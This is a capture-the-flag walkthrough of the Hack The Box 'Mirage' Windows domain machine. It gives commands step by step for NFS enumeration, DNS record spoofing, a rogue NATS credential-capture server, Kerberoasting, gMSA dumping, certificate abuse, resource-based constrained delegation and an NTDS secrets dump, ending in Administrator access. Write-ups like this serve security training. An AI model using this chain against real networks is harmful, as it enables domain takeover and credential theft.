# Mirage

> Imported from `/mnt/hgfs/CTF/HTB/Mirage.pdf`
> Category: `misc`

Mirage 1



Mirage 1
https://app.hackthebox.com/machines/Mirage




IP


  10.10.11.78


Domain/Hosts


  dc01.mirage.htb mirage.htb nats-svc.mirage.htb




Nmap Results




NFTS Shares
     We enumerate available 'NFS Shares' using 'showmount'


  showmount -e 10.10.11.78




     We create a local 'mount directory' at '/tmp/mirage'


  mkdir /tmp/mirage


     We 'mount' the remote 'NFS share' 'MirageReports' to our local 'mount point'


  sudo mount -t nfs 10.10.11.78:/MirageReports /tmp/mirage


     We 'access' and 'list files' in the mounted 'NFS directory'


  cd /tmp/mirage

  ls




Hints in PDF Files
        Attention

     We learn a new 'hostname' and prepare to 'spoof' the 'DNS record' for 'nats-svc.mirage.htb'

     Based on the contents of the PDF, we discover the hostname 'nats-svc.mirage.htb' .
     To proceed, we likely need to 'forge' a DNS entry and point it to our own 'IP address' .
     By doing so, we can launch our own 'NATS server' and intercept or emulate expected behavior to
     gain a foothold in the environment.




Fake DNS Entry
      Nats Server is Running on Port 4222




Install Nats Client
https://github.com/nats-io/natscli

     We install nats


  go install github.com/nats-io/natscli/nats@v0.0.33


Setup Fake Nats Server

        Info

     We're deploying a rogue NATS server to capture data exfiltrated via
     manipulated DNS responses


fake_nats.py


  import socket

  HOST = "0.0.0.0"
  PORT = 4222

  print(f"[+] Fake NATS Server listening on {HOST}:{PORT}")
  s = socket.socket()
  s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
  s.bind((HOST, PORT))
  s.listen(5)

  while True:
      try:
          client, addr = s.accept()
          print(f"[+] Connection from {addr}")

               # Send fake INFO – zwingend für NATS Client-Handshake
               info = b'INFO {"server_id":"FAKE","version":"2.11.0","auth_required":true}\r\n'
               client.sendall(info)

               # Read potential credentials
               data = client.recv(2048)
               print("[>] Received:")
               print(data.decode(errors='replace'))

               # Optional: Close connection or respond
               # client.sendall(b'-ERR "Authorization Violation"\r\n')
               client.close()

        except Exception as e:
            print(f"[!] Error: {e}")



     **We launch the custom fake NATS server


  python3 fake_nats.py




     We use 'nsupdate' to manually 'inject' a forged 'DNS record'


  nsupdate


     We 'spoof' the 'DNS record' for 'nats-svc.mirage.htb' by sending an 'nsupdate' to the DNS
     'server'


  server 10.10.11.78
  update add nats-svc.mirage.htb 3600 A 10.10.16.x
  send



     Our fake NATS server intercepted credentials for Dev_Account_A : hx5h7F5554fP@1337!




     Create Consumer (All Question Put Enter)


  nats --server nats://10.10.11.78:4222 \
       --user Dev_Account_A \
       --password 'hx5h7F5554fP@1337!' \
       consumer add auth_logs test --pull --ack explicit




     Read messages


  nats --server nats://10.10.11.78:4222 \
       --user Dev_Account_A \
       --password 'hx5h7F5554fP@1337!' \
       consumer next auth_logs test --count=10



     We obtained the password for user david.jjackson : pN8kQmn6b86!1234@




Bloodhound
     We collect full 'BloodHound data' as user 'nathan.aadam' from the 'mirage.htb' domain


  bloodhound-python -u nathan.aadam -p '3edc#EDC3' -c All -d mirage.htb -ns 10.10.11.78 --zip


List all Kerberoastable Accounts
The account nathan.aadam have SPNs assigned and are therefore kerberoastable




MARK.BBOND , a member of IT_SUPPORT , has the right to force a password change on JAVIER.MMARSHALL




JAVIER.MMARSHALL has ReadGMSAPassword privileges on MIRAGE-SERVICE$




nathan.aadam holds membership in the IT_ADMIN group




The account 'javier.mmarshall' is currently 'disabled'




mark.bbond is a member of the IT_SUPPORT group.




The account mark.bbond is allowed to act on DC01.mirage.htb via Resource-Based Constrained
Delegation (RBCD)




The Mashine Account DC01 Can DCSync the Domain




Get User Flag Attack Chain
     We use 'NetExec SMB' to generate a 'krb5.conf' file for 'Kerberos authentication' as
      'david.jjackson'


  nxc smb 10.10.11.78 -u david.jjackson -p 'pN8kQmn6b86!1234@' -k --generate-krb5-file
  /etc/krb5.conf


     We synchronize our 'system time' with the target's 'NTP server' using 'ntpdate'


  ntpdate 10.10.11.78


     We verify the discovered 'credentials' and immediately list available 'LDAP users'


  nxc ldap 10.10.11.78 -u david.jjackson -p 'pN8kQmn6b86!1234@' -k --users




     We use 'NetExec' to generate a 'Kerberos TGT' for user 'david.jjackson' via 'LDAP'


  nxc smb 10.10.11.78 -u david.jjackson -p 'pN8kQmn6b86!1234@' -k --generate-tgt david.jjackson


     We set the 'Kerberos ticket cache' environment variable for 'david.jjackson'


  export KRB5CCNAME=david.jjackson.ccache


     We perform 'Kerberoasting' using 'GetUserSPNs' with 'Kerberos auth' as 'david.jjackson'


  impacket-GetUserSPNs 'mirage.htb/david.jjackson' -dc-host dc01.mirage.htb -k -request




     We attempt to 'crack the TGS hash' using 'John the Ripper' with the 'rockyou.txt' wordlist


  john --wordlist=/usr/share/wordlists/rockyou.txt nathan.hash


     We use 'NetExec SMB' to generate a 'Kerberos TGT' for 'nathan.aadam' via 'dc01.mirage.htb'


  nxc smb dc01.mirage.htb -u nathan.aadam -p 'HIDDEN' -k --generate-tgt nathan.aadam


     We set the 'Kerberos cache' for 'nathan.aadam' using 'export KRB5CCNAME'


  export KRB5CCNAME=nathan.aadam.ccache


     We attempt a 'Kerberos-authenticated' 'Evil-WinRM' session as 'nathan.aadam' on
     'dc01.mirage.htb'


  evil-winrm -i dc01.mirage.htb -u nathan.aadam -r mirage.htb


User Flag 🏁
     We read the 'user flag' from 'nathan.aadam's Desktop' using 'type'


  type C:\Users\nathan.aadam\Desktop\user.txt


     We 'upload' the 'winPEASx64.exe' binary for 'local privilege escalation enumeration'


  upload winPEASx64.exe


     We execute 'winPEASx64.exe' to enumerate potential 'privilege escalation' vectors


  ./winPEASx64.exe


     Whe found AutoLogon Creds for User mark.bbond




     Whe can use this command allso


  Get-ItemProperty 'HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon' |
  Select-Object DefaultUserName, DefaultDomainName, DefaultPassword, AutoAdminLogon


        Note

     We 'reactivate the account' and 'clone the logon hours' for 'javier.mmarshall' using
      'mark.bbond’s credentials' from the 'Evil-WinRM PowerShell' session as 'nathan.aadam' .
     Since 'mark.bbond' is a member of the 'IT_Support' group, he likely has sufficient permissions to
      'reset the password' and 'enable the account' as part of delegated helpdesk rights.



     We 'enable' the 'javier.mmarshall' account and 'clone logon hours' from 'mark.bbond' using
     'PowerShell' and 'alternate credentials'


  $Password = ConvertTo-SecureString "1day@atime" -AsPlainText -Force
  $Cred = New-Object System.Management.Automation.PSCredential ("MIRAGE\mark.bbond", $Password)
  Enable-ADAccount -Identity javier.mmarshall -Cred $Cred

  $logonhours = Get-ADUser mark.bbond -Properties LogonHours | select-object -expand logonhours
  [byte[]]$hours1 = $logonhours
  Set-ADUser -Identity javier.mmarshall -Cred $Cred -Replace @{logonhours = $hours1}




        Success

     After 'activating' the 'javier.mmarshall' account, we can 'request a ticket' and use
     'gMSADumper.py' on the 'Mirage-Service$' account



     We use 'BloodyAD' with 'Kerberos auth' to 'reset the password' of 'javier.mmarshall' to
     'pa$$w0rd' as 'mark.bbond'


  bloodyAD --kerberos -u "mark.bbond" -p 'HIDDEN' -d "mirage.htb" --host "dc01.mirage.htb" set
  password "javier.mmarshall" 'pa$$w0rd'


     We generate a 'Kerberos TGT' for 'javier.mmarshall' using 'NetExec SMB' after the 'password
     reset'


  nxc smb dc01.mirage.htb -u javier.mmarshall -p 'pa$$w0rd' -k --generate-tgt javier.mmarshall


We set the 'Kerberos ticket cache' for 'javier.mmarshall' using 'export KRB5CCNAME'


  export KRB5CCNAME=javier.mmarshall.ccache


     We dump 'gMSA passwords' from the domain 'mirage.htb' using 'gMSADumper.py' with 'Kerberos
     authentication'


     gMSADumper.py -k -d mirage.htb -l dc01.mirage.htb


     **We obtained the 'NTLM hash' of the 'Mirage-Service$' account,
     Which is a computer account 🖥




Privesc
        Info

     We leveraged the 'Mirage-Service$' account to update the altSecurityIdentities of
      'mark.bbond' via Certipy , enabling certificate-based authentication. After requesting a certificate
     using the 'User' template with Kerberos authentication, we authenticated as 'mark.bbond' using
     the generated PFX and accessed the LDAP shell. From there, we configured Resource-Based
     Constrained Delegation (RBCD), granting 'mark.bbond' the right to impersonate users on
      DC01.mirage.htb . As a result, 'mark.bbond' now holds AllowedToAct rights on the Domain
     Controller



     We regenerate 'Kerberos TGTs' for both 'mark.bbond' and 'javier.mmarshall' using 'NetExec
     SMB' (Or use your existing tickets for these users)


  getTGT.py MIRAGE.HTB/Mirage-Service\$ -hashes :305806d84f7cxxxxxxx7aaf40f0c7866


  nxc smb dc01.mirage.htb -u mark.bbond -p 'HIDDEN' -k --generate-tgt mark.bbond




     We use 'Certipy' as 'Mirage-Service$' to 'update the altSecurityIdentities' of 'mark.bbond'
     in 'mirage.htb'


     KRB5CCNAME=Mirage-Service$.ccache certipy-ad account \
        -u 'Mirage-Service$' \
        -k \
        -target dc01.mirage.htb -upn 'dc01$@mirage.htb' \
        -user 'mark.bbond' update




     We request a 'certificate' for 'mark.bbond' using 'Kerberos auth' and the 'User template'
     via 'Certipy'


  KRB5CCNAME=mark.bbond.ccache certipy-ad req \
    -k \
    -target dc01.mirage.htb \
    -ca 'mirage-DC01-CA' \
    -template 'User' \
    -dc-ip 10.129.48.148




     We update the 'altSecurityIdentities' of 'mark.bbond' to enable 'certificate authentication'
     using 'Mirage-Service$' and 'Certipy'


  KRB5CCNAME=Mirage-Service$.ccache certipy-ad account \
    -u 'Mirage-Service$' \
    -k \
    -target dc01.mirage.htb \
    -upn 'mark.bbond@mirage.htb' \
    -user 'mark.bbond' update \
    -dc-ip 10.129.48.148




     We authenticate as 'mark.bbond' using the 'PFX certificate' to start an interactive 'LDAP shell'
     with 'Certipy'


  certipy-ad auth -pfx dc01.pfx -dc-ip 10.10.11.78 -ldap-shell




     We configure 'RBCD' from 'dc01$' to 'nathan.aadam' via the 'LDAP shell'


  set_rbcd dc01$ nathan.aadam




        Success

     We successfully configured 'RBCD' to allow 'nathan.aadam' to impersonate any user on 'dc01$'
     using 'S4U2Proxy'

     🔧 By setting the 'msDS-AllowedToActOnBehalfOfOtherIdentity' attribute on the computer object
      'dc01$' , we grant 'nathan.aadam' delegation rights.
     This allows him to request service tickets on behalf of other users to 'dc01.mirage.htb' , enabling lateral
     movement or privilege escalation.



     We request a 'service ticket (TGS)' for 'CIFS/dc01.mirage.htb' by impersonating 'DC01$'
     using 'getST.py'


  getST.py -spn 'CIFS/dc01.mirage.htb' -impersonate 'DC01$' 'MIRAGE.HTB/nathan.aadam:3edc#EDC3'
  -k




     We set the 'Kerberos cache' environment variable to use the 'impersonated TGS' for
     'CIFS/dc01.mirage.htb'


  export KRB5CCNAME=DC01\$@CIFS_dc01.mirage.htb@MIRAGE.HTB.ccache


     We dump 'NTDS secrets' from 'dc01.mirage.htb' using 'secretsdump.py' with the 'Kerberos
     TGS' and 'pass-the-ticket'


  secretsdump.py -k -no-pass dc01.mirage.htb




     We request a 'TGT' for 'Administrator@mirage.htb' using its 'NTLM hash' via 'getTGT.py'


  getTGT.py -hashes :7be6d4f3c2b9c0e3560f5a29exxxxxx -dc-ip 10.10.11.78
  mirage.htb/Administrator


     We set the 'Kerberos ticket cache' for 'Administrator' using 'export KRB5CCNAME'


     export KRB5CCNAME=Administrator.ccache


We establish a 'Kerberos-authenticated' 'Evil-WinRM session' as 'Administrator' on
'dc01.mirage.htb'


     evil-winrm -i dc01.mirage.htb -u Administrator -r mirage.htb


Root Flag 🏁
     We read the 'root flag' from 'Administrator’s Desktop' using 'type'


  type C:\Users\Administrator\Desktop\root.txt




                                                        1/1
